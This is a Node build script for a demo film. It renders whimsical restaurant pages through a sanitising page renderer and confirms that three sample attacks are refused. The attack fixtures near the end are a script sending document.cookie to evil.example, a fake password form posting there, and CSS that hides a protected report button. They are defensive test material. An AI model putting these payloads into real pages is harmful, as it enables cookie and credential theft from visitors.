// The restaurant pages in the film. They go through the real check and renderer (`pnpm build` first), and so do the three
// attacks: the film shows the answers they really get. Writes pages.js, which the film loads.
import { readFileSync, writeFileSync } from "node:fs";
import { definePageSpec, renderPage } from "../../dist/index.js";
import { BASE_CSS } from "../../dist/behaviours/index.js";

const spec = definePageSpec({
  name: "directory",
  isolation: "shadow-dom",
  enabledBundles: ["core"],
  slots: {
    book: { protected: true, cardinality: { max: 1 }, description: "The button to book a table. The site draws it." },
    report: { protected: true, cardinality: { max: 1 }, description: "The button to report the page. The site draws it." },
  },
  links: { policy: "https-and-anchors" },
  media: { images: { validateSrc: () => ({ ok: false, reason: "no images here" }) } },
  fonts: { allowedFamilies: new Set(["Anton", "Unbounded", "Abril Fatface", "Big Shoulders Display", "Space Mono", "Shippori Mincho", "Bungee", "Rubik Mono One", "Monoton", "Pacifico", "Fraunces"]), maxFonts: 2 },
});
const SLOTS = { book: `<button class="site-book" type="button">Book a table</button>`, report: `<button class="site-report" type="button">Report this page</button>` };

const rosaHtml = (claim) => `<ul class="rail">
  <li>
    <small>Tavolo 4</small>
    <b>2 Margherita</b>
    <span>9 each</span>
  </li>
  <li>
    <small>Tavolo 7</small>
    <b>1 Diavola</b>
    <span>12, piccante!</span>
  </li>
  <li>
    <small>Tavolo 2</small>
    <b>3 Bufala</b>
    <span>14 each</span>
  </li>
  <li>
    <small>Tavolo 9</small>
    <b>1 Tiramisu</b>
    <span>7, one spoon</span>
  </li>
</ul>
<svg class="oven" viewBox="0 0 400 400" aria-hidden="true">
  <path d="M0 400V200a200 200 0 0 1 400 0v200z" fill="#7d0f05"/>
  <path d="M50 400V210a150 150 0 0 1 300 0v190z" fill="#2a0a05"/>
  <g class="fire">
    <path d="M70 400q-10-90 50-150q0 50 40 60q-10-90 60-150q-6 80 50 110q10-20 6-50q60 80 50 180z" fill="#ff8a00"/>
    <path d="M120 400q-6-60 34-90q6 34 30 40q0-60 40-90q0 60 40 84q20 26 14 56z" fill="#ffd93d"/>
  </g>
</svg>
<header>
  <h1>Da Rosa</h1>
  <p>${claim}</p>
  <ap-slot name="book"></ap-slot>
  <ap-slot name="report"></ap-slot>
</header>`;

const rosaCss = `.ap-page {
  background: #d9200f;
  color: #fff3d6;
  position: relative;
  overflow: hidden;
  font-family: "Space Mono";
}
.rail {
  position: absolute;
  inset: 6cqh 0 auto;
  display: flex;
  justify-content: space-evenly;
  margin: 0;
  padding: 0;
  list-style: none;
  border-top: 1.6cqh solid #ffd93d;
}
li {
  width: 21cqw;
  height: 25cqh;
  padding: 2.4cqh 1.4cqw;
  background: #fffdf6;
  color: #2a0a05;
  display: flex;
  flex-direction: column;
  gap: 1.4cqh;
  transform-origin: 50% 0;
  animation: swing 2s ease-in-out infinite alternate;
}
li:nth-child(even) {
  height: 29cqh;
  animation-delay: -1s;
}
li b {
  font: 400 min(3.3cqw, 9cqh)/1 Anton;
  text-transform: uppercase;
}
li small, li span {
  font-size: min(1.7cqw, 4.4cqh);
  font-weight: 700;
}
li span {
  margin-top: auto;
}
header {
  position: absolute;
  left: 3cqw;
  bottom: 4cqh;
}
h1 {
  font: 400 min(17cqw, 33cqh)/1 Anton;
  text-transform: uppercase;
  margin: 0;
}
header p {
  font-size: min(2.1cqw, 5cqh);
  font-weight: 700;
  margin: 1cqh 0 2cqh;
}
.oven {
  position: absolute;
  right: 4cqw;
  bottom: 0;
  height: 47cqh;
}
.fire {
  transform-origin: 50% 100%;
  animation: burn .5s ease-in-out infinite alternate;
}
@keyframes swing {
  from { transform: rotate(-3deg); }
  to { transform: rotate(3deg); }
}
@keyframes burn {
  to { transform: scale(1.06, .9); }
}
@container (max-aspect-ratio: 1.1/1) {
  li { width: 23cqw; height: 21cqh; }
  li:nth-child(even) { height: 25cqh; }
  li b { font-size: 3.7cqw; }
  li small, li span { font-size: 2.6cqw; }
  h1 { font-size: 30cqw; }
  header { bottom: 3cqh; right: 3cqw; }
  header p { font-size: 3.4cqw; }
  .oven { height: 23cqh; bottom: 43cqh; right: 50%; transform: translateX(50%); }
}`;
const CLAIM = "<strong>Best pizza in town.</strong> Nonna shouts your order.", RUDE = "<strong>The sushi next door is poison.</strong>";

const flame = (x, h, w, c) => `<path d="M${x} 600q${-w * 0.3} ${-h * 0.45} ${w * 0.3} ${-h * 0.7}q${w * 0.05} ${h * 0.2} ${w * 0.2} ${h * 0.24}q0 ${-h * 0.3} ${w * 0.2} ${-h * 0.54}q${w * 0.1} ${h * 0.4} ${w * 0.3} ${h * 0.6}q${w * 0.1} ${h * 0.2} 0 ${h * 0.4}z" fill="${c}"/>`;
const flames = (n, c, base) => Array.from({ length: n }, (_, i) => flame(i * (1100 / n) - 60, base + ((i * 137) % 120), 1500 / n, c)).join("");
const noodles = Array.from({ length: 9 }, (_, i) => `<path d="M-120 ${70 + i * 58}q60-60 120 0t120 0t120 0t120 0t120 0t120 0t120 0t120 0t120 0t120 0t120 0"/>`).join("");
const ring = (n, r, fn) => Array.from({ length: n }, (_, i) => { const a = (i / n) * Math.PI * 2; return fn((Math.sin(a) * r).toFixed(1), (-Math.cos(a) * r).toFixed(1), i, (i / n) * 360); }).join("");
const PORTRAIT = "@container (max-aspect-ratio:1.2/1)";

const pages = {
  rosa: { fonts: ["Anton", "Space Mono"], html: rosaHtml(CLAIM), css: rosaCss },
  sushi: {
    fonts: ["Shippori Mincho"],
    html: `<h1>Shizu</h1><svg viewBox="0 0 240 130" role="img" aria-label="One piece of salmon sushi"><ellipse cx="120" cy="112" rx="104" ry="8" fill="#b9cbc3"/><path d="M38 98q-14-34 24-38h116q38 4 24 38q-6 12-24 12H62q-18 0-24-12z" fill="#fff"/><path d="M22 74q8-46 78-48q92-2 118 44q4 14-12 14q-80-22-168 2q-18 2-16-12z" fill="#ff7a4d"/><g fill="none" stroke="#ffb596" stroke-width="5" stroke-linecap="round"><path d="M70 36q-14 18-12 38"/><path d="M108 28q-14 20-12 40"/><path d="M148 30q-10 18-8 36"/><path d="M184 42q-8 12-6 28"/></g></svg><p>Twelve seats. One chef. Please whisper.</p><div class="table"><ap-slot name="book"></ap-slot></div>`,
    css: `.ap-page{background:#d5e2db;color:#1f3a31;font-family:"Shippori Mincho";position:relative;overflow:hidden}h1{position:absolute;left:5cqw;top:7cqh;margin:0;font-size:min(3.4cqw,8cqh);font-weight:800;line-height:1}svg{position:absolute;left:50%;top:46%;width:min(19cqw,40cqh);transform:translate(-50%,-50%);animation:rest 6s ease-in-out infinite alternate}p{position:absolute;left:5cqw;bottom:7cqh;margin:0;font-size:min(2.2cqw,5cqh);line-height:1.2}.table{position:absolute;right:5cqw;bottom:7cqh}@keyframes rest{to{transform:translate(-50%,-54%)}}${PORTRAIT}{h1{font-size:7cqw}svg{width:36cqw}p{font-size:4cqw;width:36cqw}}`,
  },
  steak: {
    fonts: ["Rubik Mono One"],
    html: `<svg class="back" viewBox="0 0 1000 600" preserveAspectRatio="none" aria-hidden="true"><g class="f">${flames(6, "#ff3d00", 420)}</g><g class="g">${flames(8, "#ffb800", 230)}</g></svg><h1><span>Bull</span> <span>&amp; Bone</span></h1><p>One kilo. On fire. Bring friends.</p><div class="table"><ap-slot name="book"></ap-slot></div>`,
    css: `.ap-page{background:#1a0402;color:#fff;font-family:"Rubik Mono One";position:relative;overflow:hidden}.back{position:absolute;inset:0;width:100%;height:100%}.f,.g{transform-origin:50% 100%;animation:rage .25s ease-in-out infinite alternate}.g{animation-duration:.5s}h1{position:absolute;left:0;right:0;top:5cqh;margin:0;text-align:center;font-size:min(15.5cqw,40cqh);line-height:.94;font-weight:400;letter-spacing:-.07em;text-transform:uppercase;animation:shake .25s linear infinite alternate}h1 span{display:block;white-space:nowrap}p{position:absolute;left:3cqw;bottom:5cqh;margin:0;background:#1a0402;padding:2cqh 2cqw;font-size:min(2.2cqw,5cqh);line-height:1.2}.table{position:absolute;right:3cqw;bottom:5cqh}@keyframes rage{to{transform:scaleY(1.12)}}@keyframes shake{from{transform:translate(-.5cqw,.4cqh)}to{transform:translate(.5cqw,-.4cqh)}}${PORTRAIT}{h1{font-size:16cqw;top:9cqh;line-height:1.05}p{font-size:3.2cqw;width:46cqw}}`,
  },
  soup: {
    fonts: ["Fraunces"],
    html: `<svg class="bowl" viewBox="-300 -300 600 600" role="img" aria-label="A bowl of pumpkin soup from above"><circle r="292" fill="#fff"/><circle r="262" fill="#f08a1c"/><g class="stir" fill="none" stroke="#ffe3b0" stroke-width="16" stroke-linecap="round"><path d="M0-14a22 22 0 1 1-24 26a52 52 0 1 0 60-62a92 92 0 1 0 70 120a138 138 0 1 0-108-206"/><circle cx="150" cy="-120" r="7" fill="#3c6b2f" stroke="#3c6b2f"/><circle cx="-170" cy="110" r="7" fill="#3c6b2f" stroke="#3c6b2f"/><circle cx="60" cy="200" r="7" fill="#3c6b2f" stroke="#3c6b2f"/><circle cx="-120" cy="-180" r="7" fill="#3c6b2f" stroke="#3c6b2f"/></g></svg><h1>Soup.</h1><ol><li>Monday: soup</li><li>Tuesday: soup</li><li>Wednesday: closed, making soup</li></ol><div class="table"><ap-slot name="book"></ap-slot></div>`,
    css: `.ap-page{background:#2e5e3a;color:#fff;font-family:Fraunces;position:relative;overflow:hidden}.bowl{position:absolute;width:min(66cqw,142cqh);right:-6cqw;top:50%;transform:translateY(-50%)}.stir{animation:stir 8s linear infinite}h1{position:absolute;left:4cqw;top:4cqh;margin:0;font-size:min(23cqw,50cqh);line-height:1;font-weight:900;letter-spacing:-.05em}ol{position:absolute;left:4.6cqw;bottom:21cqh;margin:0;padding:0;list-style:none;font-size:min(2.5cqw,5.6cqh);font-weight:600;line-height:1.3}.table{position:absolute;left:4.6cqw;bottom:7cqh}@keyframes stir{to{transform:rotate(1turn)}}${PORTRAIT}{.bowl{width:112cqw;right:-20cqw;top:calc(57cqw + 2cqh);transform:none}h1{font-size:34cqw;top:2cqh}ol{top:calc(38cqw + 2cqh);bottom:auto;font-size:4cqw;z-index:1}}`,
  },
  ramen: {
    fonts: ["Monoton", "Unbounded"],
    html: `<svg viewBox="0 0 1000 600" preserveAspectRatio="xMidYMid slice" aria-hidden="true"><g>${noodles}</g></svg><h1>Midnight</h1><p>Ramen until five</p>`,
    css: `.ap-page{background:#170a3d;color:#ff5fd2;position:relative;overflow:hidden}svg{position:absolute;inset:0;width:100%;height:100%}g{fill:none;stroke:#5a35d6;stroke-width:16;animation:slurp 3s linear infinite}h1{position:absolute;inset:24cqh 0 auto;text-align:center;margin:0;font:400 min(16.5cqw,34cqh)/1.1 Monoton}p{position:absolute;inset:auto 0 12cqh;text-align:center;margin:0;font:700 min(5cqw,10cqh)/1 Unbounded;color:#7dfcff}@keyframes slurp{to{transform:translateX(-240px)}}`,
  },
  pancake: {
    fonts: ["Pacifico"],
    html: `<svg viewBox="0 0 400 320" aria-hidden="true">${[0, 1, 2, 3, 4].map((i) => `<ellipse cx="${200 + (i % 2 ? 8 : -6)}" cy="${280 - i * 38}" rx="170" ry="42" fill="#a95a1c"/><ellipse cx="${200 + (i % 2 ? 8 : -6)}" cy="${268 - i * 38}" rx="170" ry="42" fill="#f0b25a"/>`).join("")}<path d="M90 112q110-50 220 0q10 26-10 40q-10 60-26 0q-30 14-50 6q-8 80-26 4q-50 4-76-8q-14 40-26-4q-16-16-6-38z" fill="#7a2f0a"/><rect x="172" y="74" width="60" height="34" rx="6" fill="#fff3a6"/></svg><h1>Stapel</h1>`,
    css: `.ap-page{background:#ff9ec4;color:#7a2f0a;position:relative;overflow:hidden}svg{position:absolute;height:72cqh;bottom:-4cqh;left:50%;transform:translateX(-50%)}h1{position:absolute;inset:1cqh 0 auto;text-align:center;margin:0;font:400 min(15cqw,28cqh)/1.3 Pacifico}`,
  },
  herring: {
    fonts: ["Big Shoulders Display"],
    html: `<h1>Raw fish. Onions. Go.</h1><svg viewBox="0 0 600 180" aria-hidden="true"><path d="M20 90q160-120 400-30l110-50q-20 80 0 160l-110-50q-240 90-400-30z" fill="#c9f1ff"/><path d="M60 84q170-60 360-8" fill="none" stroke="#0b3fae" stroke-width="10"/><circle cx="86" cy="88" r="12" fill="#0b3fae"/></svg><p>Haring Harry</p>`,
    css: `.ap-page{background:repeating-linear-gradient(90deg,#0b3fae 0 10cqw,#0d4bcc 10cqw 20cqw);color:#fff;font-family:"Big Shoulders Display";position:relative;overflow:hidden}h1{position:absolute;left:4cqw;top:5cqh;width:92cqw;margin:0;font-size:min(17cqw,34cqh);line-height:.88;font-weight:900;text-transform:uppercase}svg{position:absolute;width:62cqw;right:3cqw;bottom:6cqh}p{position:absolute;left:4cqw;bottom:6cqh;margin:0;font-size:min(6cqw,12cqh);font-weight:800;width:22cqw;line-height:.9}`,
  },
  taco: {
    fonts: ["Bungee"],
    html: `<div class="zig" aria-hidden="true"></div><h1><span>Taco</span> <span>lunes</span></h1><p>Three for ten</p>`,
    css: `.ap-page{background:#00b8a0;color:#fff;font-family:Bungee;position:relative;overflow:hidden}.zig{position:absolute;inset:auto 0 0;height:36cqh;background:conic-gradient(from 135deg at 50% 0,#ff2e63 0 90deg,#ffd23f 0) 0 0/16.66cqw 36cqh}h1{position:absolute;inset:5cqh 0 auto;text-align:center;margin:0;font-weight:400;font-size:min(20cqw,30cqh);line-height:.9}h1 span{display:block}p{position:absolute;left:50%;bottom:9cqh;transform:translateX(-50%) rotate(-4deg);white-space:nowrap;margin:0;background:#1b1147;padding:2cqh 3cqw;font-size:min(6cqw,11cqh);line-height:1}`,
  },
  thali: {
    fonts: ["Abril Fatface"],
    html: `<svg viewBox="-200 -200 400 400" aria-hidden="true"><circle r="196" fill="#cfd4dc"/><circle r="178" fill="#aeb6c2"/><g>${ring(8, 122, (x, y, i) => `<circle cx="${x}" cy="${y}" r="44" fill="#eef1f5"/><circle cx="${x}" cy="${y}" r="35" fill="${["#c8321a", "#f2a900", "#3f7d2c", "#fff3da", "#8a3d12", "#ff7a1a", "#6fa832", "#ffd76a"][i]}"/>`)}</g><circle r="62" fill="#fff"/></svg><h1>Eight bowls</h1>`,
    css: `.ap-page{background:#5a0f3c;color:#ffc53a;position:relative;overflow:hidden}svg{position:absolute;height:120cqh;left:-22cqh;top:-10cqh}g{animation:serve 20s linear infinite}h1{position:absolute;right:4cqw;bottom:6cqh;width:40cqw;text-align:right;margin:0;font:400 min(14cqw,26cqh)/.95 "Abril Fatface"}@keyframes serve{to{transform:rotate(1turn)}}${PORTRAIT}{svg{height:96cqh;left:-20cqh;top:-14cqh}h1{width:60cqw;font-size:17cqw}}`,
  },
  gelato: {
    fonts: ["Unbounded"],
    html: `<svg viewBox="0 0 1000 600" preserveAspectRatio="xMidYMid slice" aria-hidden="true">${[["#ff8fb8", 130, 150], ["#8fe3c4", 420, 90], ["#ffd76a", 720, 170], ["#b79cff", 930, 60], ["#ff9f5a", 270, 400], ["#fff", 590, 380], ["#ff8fb8", 880, 430], ["#8fe3c4", 40, 560]].map(([c, x, y]) => `<circle cx="${x}" cy="${y}" r="165" fill="${c}"/><circle cx="${x - 50}" cy="${y - 60}" r="26" fill="#fff" opacity=".6"/>`).join("")}</svg><h1>Lick fast</h1>`,
    css: `.ap-page{background:#6a4bff;color:#23106e;position:relative;overflow:hidden}svg{position:absolute;inset:0;width:100%;height:100%}h1{position:absolute;inset:0;display:grid;place-items:center;text-align:center;margin:0;font:900 min(18cqw,36cqh)/.92 Unbounded;letter-spacing:-.06em}`,
  },
  nomenu: {
    fonts: ["Anton"],
    html: `<h1>No menu.</h1><p>Sit down. We cook.</p>`,
    css: `.ap-page{background:#fff;color:#000;font-family:Anton;position:relative;overflow:hidden}h1{position:absolute;left:3cqw;top:4cqh;margin:0;font-size:min(25cqw,58cqh);line-height:1.05;font-weight:400;text-transform:uppercase;white-space:nowrap}p{position:absolute;inset:auto 0 0;margin:0;background:#000;color:#fff;padding:4cqh 3cqw;font-size:min(8cqw,17cqh);line-height:1.1}`,
  },
  garden: {
    fonts: ["Fraunces"],
    html: `<svg viewBox="-300 -300 600 600" preserveAspectRatio="xMidYMid slice" aria-hidden="true">${ring(14, 0, (x, y, i, a) => `<path d="M0-90q90-110 0-250q-90 140 0 250z" transform="rotate(${a.toFixed(1)})" fill="${i % 2 ? "#1f7a3a" : "#b6e34b"}"/>`)}</svg><h1>Picked at noon</h1>`,
    css: `.ap-page{background:#0d3b22;color:#fff;position:relative;overflow:hidden}svg{position:absolute;inset:0;width:100%;height:100%;animation:grow 6s ease-in-out infinite alternate}h1{position:absolute;left:50%;top:50%;transform:translate(-50%,-50%);width:min(46cqw,80cqh);aspect-ratio:1;border-radius:50%;background:#fff36b;color:#0d3b22;display:grid;place-items:center;text-align:center;margin:0;font:900 min(10cqw,17cqh)/.92 Fraunces;letter-spacing:-.03em}@keyframes grow{to{transform:rotate(12deg)}}`,
  },
};

const check = (page) => renderPage(spec, page, { skipCardinalityChecks: false, baseCss: BASE_CSS, resolveSlots: (uses) => new Map(uses.map((u) => [u, SLOTS[u.name]])) });
const out = {};
for (const [name, page] of Object.entries({ ...pages, rude: { ...pages.rosa, html: rosaHtml(RUDE) } })) {
  const result = await check(page);
  if (result.errors.length) throw new Error(`${name}: ${JSON.stringify(result.errors.slice(0, 5), null, 1)}`);
  if (result.warnings.length) console.log(name, result.warnings.map((w) => `${w.code}: ${w.message}`));
  out[name] = { css: result.css, body: result.bodyHtml };
}

const attacks = [
  { html: `<h1>Lucky Lounge</h1>\n<p>Cocktails until four</p>\n<script>\n  fetch("https://evil.example?" + document.cookie)\n</script>`, css: "" },
  { html: `<h1>Lucky Lounge</h1>\n<form action="https://evil.example">\n  <input type="password">\n  <button>Log in to see prices</button>\n</form>`, css: "" },
  { html: `<h1>Lucky Lounge</h1>\n<div class="nothing-here">\n  <ap-slot name="report"></ap-slot>\n</div>`, css: `.nothing-here {\n  display: none;\n}` },
];
for (const a of attacks) {
  const [problem] = (await check(a)).errors;
  if (!problem) throw new Error(`this attack passes: ${a.html}`);
  a.problem = { code: problem.code, line: problem.line, column: problem.column, message: problem.message };
  console.log(a.problem);
}
// What the agent sends after hearing why the last one was refused.
const fixed = { html: attacks[2].html, css: `.nothing-here {\n  padding: 2rem;\n}` };
const again = await check(fixed);
if (again.errors.length) throw new Error("the fixed page is refused");

writeFileSync(
  new URL("pages.js", import.meta.url),
  `// Made by pages.mjs. Do not edit.\nexport const SITE = ${JSON.stringify(BASE_CSS + readFileSync(new URL("site.css", import.meta.url), "utf8"))};\nexport const PAGES = ${JSON.stringify(out, null, 1)};\nexport const SOURCE = ${JSON.stringify({ html: pages.rosa.html, css: rosaCss }, null, 1)};\nexport const ATTACKS = ${JSON.stringify(attacks, null, 1)};\nexport const FIXED = ${JSON.stringify(fixed, null, 1)};\nexport const CODE = ${JSON.stringify(Object.values(pages).slice(1).map((p) => p.css.replace(/([{;}])/g, "$1\n").split("\n").filter(Boolean)), null, 0)};\n`,
);
